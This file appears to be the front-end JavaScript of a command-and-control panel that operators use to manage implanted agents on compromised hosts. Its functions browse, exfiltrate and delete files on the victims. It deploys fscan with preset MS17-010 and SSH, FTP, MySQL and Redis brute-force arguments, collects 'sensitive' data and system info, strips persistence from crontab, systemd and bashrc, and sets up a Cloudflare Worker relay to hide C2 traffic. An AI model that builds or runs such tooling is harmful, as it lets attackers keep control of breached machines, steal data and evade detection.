  drop.innerHTML = items.length
    ? items.map(c =>
        `<div class="cmd-hist-item" style="padding:5px 10px;font-family:var(--mono);font-size:11px;cursor:pointer;border-bottom:1px solid var(--border);white-space:nowrap;overflow:hidden;text-overflow:ellipsis"
              onclick="useCmdHistory(${JSON.stringify(c).replace(/"/g, "&quot;")})"
              title="${esc(c)}">❯ ${esc(c)}</div>`).join("")
    : `<div style="padding:10px;font-size:11px;color:var(--text-muted)">No command history</div>`;
}

function useCmdHistory(cmd) {
  document.getElementById("terminal-input").value = cmd;
  document.getElementById("cmd-history-drop").style.display = "none";
  document.getElementById("terminal-input").focus();
}

document.addEventListener("click", e => {
  const drop = document.getElementById("cmd-history-drop");
  if (drop && drop.style.display !== "none" && !e.target.closest("#cmd-history-drop") &&
      !e.target.closest("button[title='Command history']")) {
    drop.style.display = "none";
  }
});

// Misclick guard: every destructive confirmation names the target agent
function agentTag() {
  const a = S.selectedAgent;
  return a ? `[${a.hostname || "?"} / ${a.username || "?"}]` : "";
}

// ── Files ──────────────────────────────────────────────────────────────────

function filesAgentKey() {
  const a = S.selectedAgent;
  if (!a) return null;
  if (a.agent_uuid) return `c2_files_path_u_${a.agent_uuid}`;
  const sibs = (a.sibling_ids || [a.id]).slice().sort().join("_");
  return `c2_files_path_${sibs}`;
}

function filesRestorePath() {
  const key = filesAgentKey();
  const el  = document.getElementById("files-path");
  if (!el) return;
  if (key) {
    const saved = localStorage.getItem(key);
    if (saved) { el.value = saved; return; }
  }
  el.value = "/";
}

// FORANG: Windows session path awareness (default directory / joining / parent / breadcrumb separator)
function _isWinAgent() {
  return !!(S.selectedAgent && /win/i.test(S.selectedAgent.os || ""));
}
function _winHome() { return "C:\\Users\\Public"; }
function _joinPath(dir, name) {
  if (_isWinAgent()) return dir.replace(/[\\]+$/, "") + "\\" + name;
  return dir.replace(/\/+$/, "") + "/" + name;
}
function filesGo(path) {
  document.getElementById("files-path").value = path;
  filesRefresh();
}

async function filesRefresh(gen = null, force = false) {
  if (!S.selectedAgent) return;
  const myGen = gen ?? S.agentGen;
  let path = document.getElementById("files-path").value.trim() || (_isWinAgent() ? _winHome() : "/");
  if (_isWinAgent() && !/^\w:[\/]/.test(path)) path = _winHome();
  const key  = filesAgentKey();
  if (key) localStorage.setItem(key, path);

  // Cache-first: render from cache without sending ls to the agent (only the refresh button sets force=true).
  // With no cache, collect once with ls; afterwards directory changes read from the DB.
  const r = await fetch(`/api/files/${S.selectedAgent.id}?path=${encodeURIComponent(path)}`);
  const d = await r.json().catch(() => ({}));
  if (myGen !== null && myGen !== S.agentGen) return;

  if (d.entries?.length) {
    renderFileList(path, d.entries);
    if (!force) return;   // Cache present and not a forced refresh → stop here, send no command
  } else {
    document.getElementById("file-status-bar").textContent =
      `Waiting for the Agent to return the directory listing…  ·  ${path}`;
    renderBreadcrumb(path);
  }

  // Send nothing while the Agent is offline — read the cache only (the echo never comes back and it just ties up the channel)
  if (!isAgentOnline()) {
    document.getElementById("file-status-bar").textContent =
      `Agent offline · showing cached data · ${path}`;
    return;
  }

  const r2 = await fetch("/api/command", {
    method:  "POST",
    headers: { "Content-Type": "application/json" },
    body:    JSON.stringify({ agent_id: S.selectedAgent.id, command: `ls ${path}` }),
  });
  if (!r2.ok) {
    const d2 = await r2.json().catch(() => ({}));
    toast(`Refresh failed: ${d2.error || r2.status}`, "error");
    return;
  }
}

async function loadFileCache(path, gen = null) {
  if (!S.selectedAgent) return;
  const myGen = gen ?? S.agentGen;
  const r = await fetch(`/api/files/${S.selectedAgent.id}?path=${encodeURIComponent(path)}`);
  const d = await r.json();
  if (myGen !== null && myGen !== S.agentGen) return;   // stale — drop
  if (d.entries?.length) renderFileList(path, d.entries);
  else {
    document.getElementById("file-status-bar").textContent =
      `Waiting for the Agent to return the directory listing…  ·  ${path}`;
    renderBreadcrumb(path);
  }
}

function renderBreadcrumb(path) {
  const bc = document.getElementById("files-breadcrumb");
  if (!bc) return;
  const parts = path.split(_isWinAgent() ? "\\" : "/").filter(Boolean);
  let html = `<span class="bc-seg" style="cursor:pointer;color:var(--accent)" onclick="filesGo('/')">/</span>`;
  let acc = _isWinAgent() ? "" : "";
  parts.forEach((p, i) => {
    acc += (_isWinAgent() ? (i === 0 ? "" : "\\") : "/") + p;
    if (_isWinAgent() && i === 0) acc = p;
    const target = acc;
    html += `<span style="color:var(--text-muted)"> › </span>
             <span class="bc-seg" style="cursor:pointer" onclick="filesGo('${esc(target)}')">${esc(p)}</span>`;
  });
  bc.innerHTML = html;
}

// Icon/type hint by extension (display only — real type comes from magic
// bytes at preview time, so extensionless Linux files preview correctly).
function fileHint(name) {
  const n = name.toLowerCase();
  if (/\.(conf|cfg|ini|env|list|sources)$/.test(n))    return { icon: "⚙️", type: "conf" };
  if (/\.(log|out|err)$/.test(n))                      return { icon: "📜", type: "log" };
  if (/\.(sh|bash|zsh)$/.test(n))                      return { icon: "🔧", type: "script" };
  if (/\.(py|pl|rb|js|rs|go|c|h)$/.test(n))            return { icon: "🐍", type: "code" };
  if (/\.(json|xml|yaml|yml|toml)$/.test(n))           return { icon: "🗂", type: "data" };
  if (/\.(png|jpg|jpeg|gif|webp|svg|bmp)$/.test(n))    return { icon: "🖼", type: "image" };
  if (/\.(tar|gz|tgz|bz2|xz|zip|7z)$/.test(n))         return { icon: "📦", type: "archive" };
  if (/^\.?(bashrc|profile|env|passwd|shadow|hosts|fstab|crontab)/.test(n)) return { icon: "🔑", type: "system" };
  return { icon: "📄", type: "file" };
}

function renderFileList(path, entries) {
  document.getElementById("files-path").value = path;
  document.getElementById("file-status-bar").textContent =
    `${entries.length} item(s)  ·  ${path}`;
  renderBreadcrumb(path);

  // Sort: dirs first, then files alphabetically
  entries.sort((a, b) => {
    if (a.is_dir !== b.is_dir) return a.is_dir ? -1 : 1;
    return a.name.localeCompare(b.name);
  });

  const tbody = document.getElementById("files-body");
  tbody.innerHTML = entries.map(e => {
    const isDir = e.is_dir;
    const name  = esc(e.name);
    const hint  = fileHint(e.name);
    const size  = isDir ? "—" : fmtSize(e.size || 0);
    const icon  = isDir ? "📁" : hint.icon;
    const cls   = isDir ? "file-name dir" : "file-name";
    // Click a directory name → enter; click a FILE name → preview (no download popup)
    const open  = isDir
      ? `onclick="enterDir('${esc(e.name)}')"`
      : `onclick="previewFile('${esc(e.name)}')" style="cursor:zoom-in" title="Preview"`;
    const acts  = isDir
      ? `<button class="btn-sm" onclick="enterDir('${esc(e.name)}')">Open</button>`
      : `<button class="btn-sm" onclick="previewFile('${esc(e.name)}')">👁 Preview</button>
         <button class="btn-sm" onclick="downloadFile('${esc(e.name)}')" title="Retrieve to Library">⬇</button>
         <button class="btn-sm btn-danger" onclick="deleteFile('${esc(e.name)}')">🗑</button>`;
    return `<tr>
      <td><span class="${cls}" ${open}>${icon} ${name}</span></td>
      <td class="td-muted">${isDir ? "DIR" : hint.type}</td>
      <td class="td-muted">${size}</td>
      <td style="display:flex;gap:4px">${acts}</td>
    </tr>`;
  }).join("");
}

function enterDir(name) {
  const cur = document.getElementById("files-path").value.trim() || (_isWinAgent() ? _winHome() : "/");
  const next = _joinPath(cur, name);
  document.getElementById("files-path").value = next;
  filesRefresh();
}

function filesGoUp() {
  const cur = document.getElementById("files-path").value.trim() || (_isWinAgent() ? _winHome() : "/");
  const sep  = _isWinAgent() ? "\\" : "/";
  if (!cur.includes(sep)) return;
  const idx = cur.lastIndexOf(sep);
  const parent = idx <= 2 ? cur.slice(0, 3) : cur.slice(0, idx); // C:\ keep the drive letter
  document.getElementById("files-path").value = parent || sep;
  filesRefresh();
}

async function downloadFile(name) {
  if (!S.selectedAgent) return;
  const path = document.getElementById("files-path").value.trim() || (_isWinAgent() ? _winHome() : "/");
  const full = _joinPath(path, name);
  const sent = await sendRaw(`upload ${full}`);
  if (!sent.ok) { toast("Download request failed: " + sent.error, "error"); return; }
  toast(`Download request sent → file will appear in Library`, "info");
}

async function previewFile(name) {
  if (!S.selectedAgent) return;
  const path = document.getElementById("files-path").value.trim() || (_isWinAgent() ? _winHome() : "/");
  const full = _joinPath(path, name);
  showPreviewLoading(full);
  await sendRaw(`readfile ${full}`);
}

async function deleteFile(name) {
  if (!S.selectedAgent) return;
  if (!confirm(`Delete this file on ${agentTag()}?\n\n  ${name}\n\nThis cannot be undone.`)) return;
  const path = document.getElementById("files-path").value.trim() || (_isWinAgent() ? _winHome() : "/");
  const full = _joinPath(path, name);
  const sent = await sendRaw(`rm -f "${full}"`);
  if (!sent.ok) { toast("Failed to send the delete command: " + sent.error, "error"); return; }
  toast(`Delete command sent to ${agentTag()}: ${name}`, "info");
}

// ── File preview modal (magic-byte sniffed) ─────────────────────────────────

const _previewState = { bytes: null, mime: "", filename: "preview.bin" };

function showPreviewLoading(fullPath) {
  const modal = document.getElementById("preview-modal");
  if (!modal) return;
  modal.style.display = "flex";
  document.getElementById("preview-kind-badge").textContent = "…";
  document.getElementById("preview-path").textContent = fullPath;
  document.getElementById("preview-size").textContent = "loading";
  document.getElementById("preview-dl-btn").style.display = "none";
  document.getElementById("preview-body").innerHTML =
    `<div style="padding:40px;text-align:center;color:var(--text-muted);font-size:12px">
       ⏳ Reading the file over the C2 channel…</div>`;
  _previewState.bytes = null;
}

function closePreview() {
  const modal = document.getElementById("preview-modal");
  if (modal) modal.style.display = "none";
  const body = document.getElementById("preview-body");
  if (body) body.innerHTML = "";   // release any blob object URLs
}

function b64ToBytes(b64) {
  const bin = atob(b64);
  const u8  = new Uint8Array(bin.length);
  for (let i = 0; i < bin.length; i++) u8[i] = bin.charCodeAt(i);
  return u8;
}

// Sniff content kind from the first bytes — works for extensionless files.
function sniffKind(u8, name) {
  const s = u8.length >= 16 ? u8.subarray(0, 16) : u8;
  const hex = Array.from(s).map(b => b.toString(16).padStart(2, "0")).join("");
  const ascii = Array.from(s).map(b => (b >= 32 && b < 127) ? String.fromCharCode(b) : "").join("");
  if (hex.startsWith("89504e47")) return { kind: "IMAGE", mime: "image/png",  ext: "png" };
  if (hex.startsWith("ffd8ff"))   return { kind: "IMAGE", mime: "image/jpeg", ext: "jpg" };
  if (ascii.startsWith("GIF8"))   return { kind: "IMAGE", mime: "image/gif",  ext: "gif" };
  if (ascii.startsWith("RIFF") && ascii.endsWith("WEBP")) return { kind: "IMAGE", mime: "image/webp", ext: "webp" };
  if (ascii.startsWith("%PDF"))   return { kind: "PDF",   mime: "application/pdf", ext: "pdf" };
  if (ascii.startsWith("<svg") || ascii.startsWith("<?xml")) return { kind: "IMAGE", mime: "image/svg+xml", ext: "svg" };
  if (hex.startsWith("1f8b"))     return { kind: "GZIP",  mime: "application/gzip", ext: "gz" };
  if (ascii.startsWith("ustar"))  return { kind: "TAR",   mime: "application/x-tar", ext: "tar" };
  if (hex.startsWith("7f454c46")) return { kind: "ELF",   mime: "application/x-elf", ext: "elf" };
  // Zip family (jar/docx/xlsx/apk...)
  if (hex.startsWith("504b0304") || hex.startsWith("52617221")) return { kind: "ARCHIVE", mime: "application/zip", ext: "zip" };
  if (name && /\.(json)$/i.test(name)) return { kind: "TEXT", mime: "text/plain", ext: "json" };
  return { kind: "TEXT", mime: "text/plain", ext: "txt" };
}

function hexDump(u8, limit = 2048) {
  let out = "";
  const n = Math.min(u8.length, limit);
  for (let i = 0; i < n; i += 16) {
    const row = u8.subarray(i, i + 16);
    const h = Array.from(row).map(b => b.toString(16).padStart(2, "0")).join(" ").padEnd(47, " ");
    const a = Array.from(row).map(b => (b >= 32 && b < 127) ? String.fromCharCode(b) : ".").join("");
    out += i.toString(16).padStart(8, "0") + "  " + h + "  |" + a + "|\n";
  }
  if (u8.length > limit) out += `… ${u8.length} bytes total (showing the first ${limit} bytes)\n`;
  return out;
}

function openPreviewModal(payload) {
  const modal = document.getElementById("preview-modal");
  if (!modal || modal.style.display === "none") return;   // nobody asked for a preview
  const bodyEl = document.getElementById("preview-body");
  const badge  = document.getElementById("preview-kind-badge");
  const path   = payload.path || "preview";
  const name   = path.split("/").pop() || "preview.bin";

  document.getElementById("preview-path").textContent = path;
  document.getElementById("preview-size").textContent = fmtSize(payload.size || 0);
  _previewState.filename = name;

  // Text path: agent sent valid UTF-8 content directly
  if (payload.content != null) {
    let text = payload.content;
    let kind = sniffKind(b64ToBytes(btoa(unescape(encodeURIComponent(text)))), name).kind;
    if (/\.json$/i.test(name)) {
      try { text = JSON.stringify(JSON.parse(text), null, 2); kind = "JSON"; } catch {}
    }
    badge.textContent = kind === "TEXT" ? "TEXT" : kind;
    bodyEl.innerHTML =
      `<pre style="margin:0;padding:14px;font-family:var(--mono);font-size:11px;line-height:1.55;color:#c9d1d9;white-space:pre-wrap;word-break:break-all">${esc(text)}</pre>`;
    return;
  }

  // Binary path: decode base64 and sniff magic bytes
  if (!payload.b64) { closePreview(); return; }
  const u8 = b64ToBytes(payload.b64);
  const sn = sniffKind(u8, name);
  _previewState.bytes = u8;
  _previewState.mime  = sn.mime;
  badge.textContent = sn.kind;
  document.getElementById("preview-dl-btn").style.display = "inline-block";

  if (sn.kind === "IMAGE") {
    const blob = new Blob([u8], { type: sn.mime });
    const url  = URL.createObjectURL(blob);
    bodyEl.innerHTML =
      `<div style="display:flex;align-items:center;justify-content:center;min-height:300px;padding:16px;background:#111">
         <img src="${url}" style="max-width:100%;max-height:70vh;border-radius:4px" alt="preview">
       </div>`;
    return;
  }
  if (sn.kind === "PDF") {
    const blob = new Blob([u8], { type: "application/pdf" });
    const url  = URL.createObjectURL(blob);
    bodyEl.innerHTML =
      `<iframe src="${url}" style="width:100%;height:70vh;border:0"></iframe>`;
    return;
  }
  // ELF / archive / gzip / unknown binary → hex dump (always previewable,
  // never a forced download popup)
  const desc = {
    ELF: "ELF executable", GZIP: "gzip compressed data", TAR: "tar archive",
    ARCHIVE: "zip archive",
  }[sn.kind] || "binary file";
  bodyEl.innerHTML =
    `<div style="padding:8px 14px;font-size:11px;color:var(--text-muted);border-bottom:1px solid var(--border)">
       ${desc} · magic sniff (independent of the extension)
     </div>
     <pre style="margin:0;padding:14px;font-family:var(--mono);font-size:11px;line-height:1.5;color:#c9d1d9">${esc(hexDump(u8))}</pre>`;
}

function previewDownload() {
  if (!_previewState.bytes) return;
  const blob = new Blob([_previewState.bytes], { type: _previewState.mime || "application/octet-stream" });
  const url  = URL.createObjectURL(blob);
  const a    = document.createElement("a");
  a.href = url;
  a.download = _previewState.filename;
  a.click();
  setTimeout(() => URL.revokeObjectURL(url), 5000);
}

async function uploadFile() {
  const input = document.getElementById("file-upload-input");
  const file  = input.files[0];
  if (!file || !S.selectedAgent) return;
  const dest = document.getElementById("files-path").value.trim() || "/tmp";
  const form = new FormData();
  form.append("agent_id",  S.selectedAgent.id);
  form.append("dest_path", dest);
  form.append("file",      file);
  toast(`Uploading ${file.name}…`, "info");
  const r = await fetch("/api/files/upload", { method: "POST", body: form });
  const d = await r.json();
  toast(d.ok ? `Upload started: ${file.name}` : `Error: ${d.error}`,
        d.ok ? "success" : "error");
  input.value = "";
}

// sendit.sh: upload from agent to temp URL, controller auto-downloads it back
async function senditFile(name) {
  if (!S.selectedAgent) return;
  const path = document.getElementById("files-path").value.trim() || (_isWinAgent() ? _winHome() : "/");
  const full = _joinPath(path, name);

  const r = await fetch("/api/files/sendit", {
    method:  "POST",
    headers: { "Content-Type": "application/json" },
    body:    JSON.stringify({
      agent_id: S.selectedAgent.id,
      filepath: full,
      filename: name,
    }),
  });
  const d = await r.json();
  if (d.ok) {
    toast(`🌐 ${name} upload command sent — will auto-download when agent responds`, "info");
  } else {
    toast(d.error || "sendit failed", "error");
  }
}

// ── Scan (fscan) ────────────────────────────────────────────────────────────

// Track command_ids that belong to scan actions so SSE routes them to scan output
const _scanCmdIds = new Set();

const _SCAN_EXAMPLES = [
  {
    label: "Full scan C segment",
    args:  "-h 192.168.1.1/24 -np -o /tmp/r.txt",
  },
  {
    label: "Common ports only (fast)",
    args:  "-h 192.168.1.1/24 -np -nobr -nopoc -p 22,80,443,3306,3389,6379,8080,8443 -o /tmp/r.txt",
  },
  {
    label: "MS17-010 scan",
    args:  "-h 192.168.1.1/24 -m ms17010 -np -o /tmp/r.txt",
  },
  {
    label: "Service brute-force (ssh/ftp/mysql/redis)",
    args:  "-h 192.168.1.1/24 -m ssh,ftp,mysql,redis -np -nopoc -o /tmp/r.txt",
  },
  {
    label: "Web fingerprint + vuln scan",
    args:  "-h 192.168.1.1/24 -m webonly -np -nobr -o /tmp/r.txt",
  },
];

function _renderScanExamples() {
  const el = document.getElementById("scan-examples");
  if (!el) return;
  el.innerHTML = _SCAN_EXAMPLES.map((ex, i) => {
    const safe = ex.args.replace(/&/g,"&amp;").replace(/"/g,"&quot;");
    return `<div style="display:flex;align-items:flex-start;gap:6px;margin-bottom:8px;padding:6px 8px;background:var(--bg-2);border-radius:4px;border:1px solid var(--border)">
      <div style="flex:1;min-width:0">
        <div style="font-size:11px;color:var(--text-muted);margin-bottom:3px">${esc(ex.label)}</div>
        <code style="font-size:11px;color:var(--text-dim);word-break:break-all;line-height:1.5">${esc(ex.args)}</code>
      </div>
      <button class="btn-sm" style="flex-shrink:0;margin-top:1px" title="Copy to args box"
        onclick="(function(){document.getElementById('sc-args').value=${JSON.stringify(ex.args)};toast('Copied to args','success')})()">📋</button>
    </div>`;
  }).join("");
}

function scanAppendOutput(text, ts) {
  const pre = document.getElementById("sc-output");
  if (!pre) return;
  const isBlank = pre.textContent.startsWith("Scan output will appear");
  if (isBlank) pre.textContent = "";
  pre.textContent += (pre.textContent ? "\n" : "") + text;
  pre.scrollTop = pre.scrollHeight;
  const tsEl = document.getElementById("sc-out-ts");
  if (tsEl && ts) tsEl.textContent = ts;

  // Auto-save to Library/scans/ so it appears in the report
  if (!S.selectedAgent) return;
  const readCmd = document.getElementById("sc-read-cmd")?.value?.trim() || "";
  fetch(`/api/scan/save_result/${S.selectedAgent.id}`, {
    method: "POST", headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ content: text, label: readCmd }),
  }).then(r => r.json()).then(d => {
    if (d.ok) toast(`Scan result saved → Library/scans/ (${d.filename?.split("/").pop()})`, "info");
  }).catch(() => {});
}

function scanClearOutput() {
  const pre = document.getElementById("sc-output");
  if (pre) pre.textContent = "Scan output will appear here after clicking 📄 Read…";
  const tsEl = document.getElementById("sc-out-ts");
  if (tsEl) tsEl.textContent = "";
}

async function onScanTab() {
  _renderScanExamples();
  const r = await fetch("/api/scan/config").catch(() => null);
  if (r && r.ok) {
    const d = await r.json().catch(() => ({}));
    if (d.scan_url) {
      const el = document.getElementById("sc-url");
      if (el) el.value = d.scan_url;
    }
  }
}

async function scanSaveConfig() {
  const url = (document.getElementById("sc-url")?.value || "").trim();
  if (!url) { toast("An empty URL keeps the saved address; enter - to clear it", "info"); return; }
  const r = await fetch("/api/scan/config", {
    method: "POST", headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ scan_url: url }),
  });
  toast(r.ok ? "URL saved" : "Save failed", r.ok ? "success" : "error");
}

async function scanAction(action) {
  if (!S.selectedAgent) { toast("Select an agent first", "error"); return; }
  const aid  = S.selectedAgent.id;
  const args = (document.getElementById("sc-args")?.value || "").trim();

  if ((action === "deploy" || action === "run") && !args) {
    toast("Enter scan arguments first", "error"); return;
  }

  const eps = { deploy:"/api/scan/deploy", run:"/api/scan/run", stop:"/api/scan/stop", sweep:"/api/scan/sweep" };
  const body = { agent_id: aid };
  if (args && (action === "deploy" || action === "run")) body.args = args;

  const r = await fetch(eps[action], {
    method: "POST", headers: { "Content-Type": "application/json" },
    body: JSON.stringify(body),
  });
  const d = await r.json().catch(() => ({}));
  if (!r.ok) { toast(d.error || `${action} failed`, "error"); return; }

  // Track command_id so SSE routes response to scan output area
  if (d.command_id) _scanCmdIds.add(d.command_id);

  const labels = {
    deploy: "⬇ Download & Run sent — scan running in background",
    run:    "▶ Run sent — scan running in background",
    stop:   "⏹ Stop sent",
    sweep:  "🧹 Sweep sent — binary removed",
  };
  toast(labels[action] || "Sent", action === "sweep" ? "warning" : "success");
}

async function scanReadResult() {
  if (!S.selectedAgent) { toast("Select an agent first", "error"); return; }
  const cmd = (document.getElementById("sc-read-cmd")?.value || "").trim();
  if (!cmd) { toast("Enter a read command (e.g. cat /tmp/r.txt)", "error"); return; }

  const r = await fetch("/api/scan/result", {
    method: "POST", headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ agent_id: S.selectedAgent.id, cmd }),
  });
  const d = await r.json().catch(() => ({}));
  if (!r.ok) { toast(d.error || "Failed", "error"); return; }

  // Track command_id → output goes to scan output area, not Terminal
  if (d.command_id) _scanCmdIds.add(d.command_id);
  toast("Read command sent — output appears on the right", "info");
}

// ── SysInfo ────────────────────────────────────────────────────────────────

async function onSysInfoTab() {
  if (!S.selectedAgent) return;
  await refreshSysinfoHistory();

  const r = await fetch(`/api/sysinfo/${S.selectedAgent.id}`);
  const d = await r.json();

  if (d.latest) {
    renderSysinfo(d.latest.content, d.latest.collected_at);
  } else if (!S.sysinfoRequested) {
    S.sysinfoRequested = true;
    document.getElementById("sysinfo-content").innerHTML =
      '<div style="padding:16px" class="spinner-wrap"><div class="spinner"></div><span>Collecting system info…</span></div>';
    await sendRaw("sysinfo");
    setTimeout(() => {
      const el = document.getElementById("sysinfo-content");
      if (el.querySelector(".spinner-wrap")) {
        el.innerHTML = `<div style="padding:16px;color:var(--yellow)">
          ⚠ No response after 120 s — agent may be offline.
          <button class="btn-sm" onclick="retrySysinfo()">↺ Retry</button></div>`;
      }
    }, 120_000);
  }
}

function retrySysinfo() {
  S.sysinfoRequested = false;
  onSysInfoTab();
}

async function uninstallAgent() {
  if (!S.selectedAgent) { toast("Select an agent on the left first", "error"); return; }
  const name = S.selectedAgent.hostname || S.selectedAgent.id;
  const ok = confirm(`⚠ Uninstall the Agent on ${agentTag()}?\n\nThis will:\n- remove persistence (crontab / systemd / bashrc)\n- delete the binary\n- stop the Agent from calling back\n\nThe Agent entry stays in the list for reference.`);
  if (!ok) return;
  const ok2 = confirm(`Final confirmation for ${agentTag()}: this cannot be undone. Really uninstall?`);
  if (!ok2) return;
  const r = await fetch("/api/command", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ agent_id: S.selectedAgent.id, command: "uninstall" }),
  });
  if (r.ok) {
    toast("Uninstall command sent — agent will self-destruct", "warning");
  } else {
    const d = await r.json().catch(() => ({}));
    toast(d.error || "Failed to send uninstall", "error");
  }
}

async function triggerSysinfo() {
  if (!S.selectedAgent) return;
  S.sysinfoRequested = true;
  document.getElementById("sysinfo-content").innerHTML =
    '<div style="padding:16px" class="spinner-wrap"><div class="spinner"></div><span>Refreshing…</span></div>';
  await sendRaw("sysinfo");
}

async function refreshSysinfoHistory() {
  if (!S.selectedAgent) return;
  const r   = await fetch(`/api/sysinfo/${S.selectedAgent.id}`);
  const d   = await r.json();
  const sel = document.getElementById("sysinfo-history-sel");
  const hist = d.history || [];
  S.sysinfoHistory = hist;  // consumed by loadSysinfoSnapshot for titles
  if (hist.length > 1) {
    sel.style.display = "block";
    sel.innerHTML = '<option value="">Latest</option>' +
      hist.map(h => `<option value="${h.id}">${h.collected_at}</option>`).join("");
  } else {
    sel.style.display = "none";
  }
}

async function loadSysinfoSnapshot() {
  if (!S.selectedAgent) return;
  const sid = document.getElementById("sysinfo-history-sel").value;
  if (!sid) {
    const r = await fetch(`/api/sysinfo/${S.selectedAgent.id}`);
    const d = await r.json();
    if (d.latest) renderSysinfo(d.latest.content, d.latest.collected_at);
    return;
  }
  const r = await fetch(`/api/sysinfo/${S.selectedAgent.id}/${sid}`);
  const d = await r.json();
  if (d.content) {
    // Find the timestamp for this snapshot from the history list
    const entry = (S.sysinfoHistory || []).find(h => String(h.id) === String(sid));
    renderSysinfo(d.content, entry ? entry.collected_at : `snapshot #${sid}`);
  }
}

function renderSysinfo(content, ts) {
  document.getElementById("sysinfo-title").textContent = `System Info — ${ts}`;
  const el = document.getElementById("sysinfo-content");
  el.textContent = content;
}

// ── Sensitive ──────────────────────────────────────────────────────────────

async function onSensitiveTab() {
  if (!S.selectedAgent) return;
  await refreshSensitiveHistory();

  const r = await fetch(`/api/sensitive/${S.selectedAgent.id}`);
  const d = await r.json();

  if (d.latest) {
    renderSensitive(d.latest.content, d.latest.collected_at);
  } else if (!S.sensitiveRequested) {
    S.sensitiveRequested = true;
    document.getElementById("sensitive-content").innerHTML =
      '<div style="padding:16px" class="spinner-wrap"><div class="spinner"></div><span>Collecting sensitive info…</span></div>';
    await sendRaw("sensitive");
    // Same 120s timeout as SysInfo
    setTimeout(() => {
      const el = document.getElementById("sensitive-content");
      if (el && el.querySelector(".spinner-wrap")) {
        el.innerHTML = `<div style="padding:16px;color:var(--yellow)">
          ⚠ No response after 120 s — agent may be offline.
          <button class="btn-sm" onclick="retrySensitive()">↺ Retry</button></div>`;
      }
    }, 120_000);
  }
}

async function triggerSensitive() {
  if (!S.selectedAgent) return;
  S.sensitiveRequested = true;
  document.getElementById("sensitive-content").innerHTML =
    '<div style="padding:16px" class="spinner-wrap"><div class="spinner"></div><span>Recollecting…</span></div>';
  await sendRaw("sensitive");
}

function retrySensitive() {
  S.sensitiveRequested = false;
  onSensitiveTab();
}

async function refreshSensitiveHistory() {
  if (!S.selectedAgent) return;
  const r    = await fetch(`/api/sensitive/${S.selectedAgent.id}`);
  const d    = await r.json();
  const sel  = document.getElementById("sensitive-history-sel");
  const hist = d.history || [];
  S.sensitiveHistory = hist;  // consumed by loadSensitiveSnapshot for titles
  if (hist.length > 1) {
    sel.style.display = "block";
    sel.innerHTML = '<option value="">Latest</option>' +
      hist.map(h => `<option value="${h.id}">${h.collected_at}</option>`).join("");
  } else {
    sel.style.display = "none";
  }
}

async function loadSensitiveSnapshot() {
  if (!S.selectedAgent) return;
  const sid = document.getElementById("sensitive-history-sel").value;
  if (!sid) {
    const r = await fetch(`/api/sensitive/${S.selectedAgent.id}`);
    const d = await r.json();
    if (d.latest) renderSensitive(d.latest.content, d.latest.collected_at);
    return;
  }
  const r = await fetch(`/api/sensitive/${S.selectedAgent.id}/${sid}`);
  const d = await r.json();
  if (d.content) {
    const entry = (S.sensitiveHistory || []).find(h => String(h.id) === String(sid));
    renderSensitive(d.content, entry ? entry.collected_at : `snapshot #${sid}`);
  }
}

function renderSensitive(content, ts) {
  document.getElementById("sensitive-title").textContent = `Sensitive Information — ${ts}`;
  const el = document.getElementById("sensitive-content");

  // Parse sections
  const sections = [];
  let cur = { title: "General", lines: [] };
  for (const line of content.split("\n")) {
    const t = line.trim();
    if (/^\[.+\]$/.test(t) || /^={3,}/.test(t) || /^-{3,}/.test(t)) {
      if (cur.lines.join("").trim()) sections.push({ ...cur });
      cur = { title: t.replace(/[\[\]=\-]/g, "").trim() || t, lines: [] };
    } else {
      cur.lines.push(line);
    }
  }
  if (cur.lines.join("").trim()) sections.push(cur);

  if (sections.length <= 1) {
    el.innerHTML = `<div class="section-content">${esc(content)}</div>`;
    return;
  }

  el.innerHTML = sections.filter(s => s.lines.join("").trim()).map(s => `
    <div class="section-block">
      <div class="section-title">${esc(s.title)}</div>
      <div class="section-content">${esc(s.lines.join("\n").trim())}</div>
    </div>`).join("");
}

// ── Cloudflare Worker admin (one-click relay deployment) ─────────────────────

async function loadWorkerAdmin() {
  const r = await fetch("/api/worker_admin/state").catch(() => null);
  if (!r || !r.ok) return;
  const d = await r.json();
  const st = document.getElementById("wka-status");
  if (st) st.textContent = d.cf_token_masked ? `Token saved (${d.cf_token_masked})` : "Token not configured";
  const nm = document.getElementById("wka-name");
  if (nm && d.worker_name) nm.value = d.worker_name;
  const authEl = document.getElementById("wka-auth");
  const pathEl = document.getElementById("wka-path");
  if (authEl) {
    authEl.value = "";
    authEl.placeholder = d.worker_secret_set ? "Set; leave empty to reuse" : "relay shared secret";
  }
  if (pathEl) {
    pathEl.value = "";
    pathEl.placeholder = d.worker_path_set ? "Set; leave empty to reuse" : "PATH_SECRET";
  }
  const log = document.getElementById("wka-log");
  if (log && d.last_deploy_log) {
    log.style.display = "block";
    log.textContent = d.last_deploy_log;
  }
}

function wkaGen(id, nbytes) {
  const bytes = new Uint8Array(nbytes);
  crypto.getRandomValues(bytes);
  const hex = [...bytes].map(b => b.toString(16).padStart(2, "0")).join("");
  document.getElementById(id).value = hex.slice(0, nbytes * 2);
}

async function wkaDeploy() {
  const btn = event.target;
  const log = document.getElementById("wka-log");
  log.style.display = "block";
  log.textContent = "⏳ Deploying (create DB → create tables → upload → cron → enable, about 10–30s)…";
  btn.disabled = true;
  try {
    const body = {
      cf_token: document.getElementById("wka-token").value.trim(),
      worker_name: document.getElementById("wka-name").value.trim() || "c2relay",
      account_id: document.getElementById("wka-account").value.trim(),
      auto_save_settings: document.getElementById("wka-autocfg").checked,
    };
    const auth = document.getElementById("wka-auth").value.trim();
    const path = document.getElementById("wka-path").value.trim();
    if (auth) body.auth_secret = auth;
    if (path) body.path_secret = path;

    const r = await fetch("/api/worker_admin/deploy", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(body),
    });
    const d = await r.json();
    let extra = "";
    if (d.full_url) {
      extra = d.secrets_written
        ? `\n\n🎉 Relay address: ${d.full_url}\n   Written into Settings + Builder. Open Builder and confirm it shows 🔀 dual channel; verify the GitHub Token/Repo before building.`
        : `\n\n🎉 Relay address: ${d.full_url}\n   Not written automatically. Enter the URL / Secret / Path in Settings and Builder.`;
    }
    log.textContent = (d.steps || []).join("\n") + extra;
    if (d.ok) toast("Worker relay deployed", "success");
    loadWorkerAdmin();
  } catch (e) {
    log.textContent += "\n✗ Request failed: " + e;
  } finally {
    btn.disabled = false;
  }
}

// ── Tunnel ─────────────────────────────────────────────────────────────────

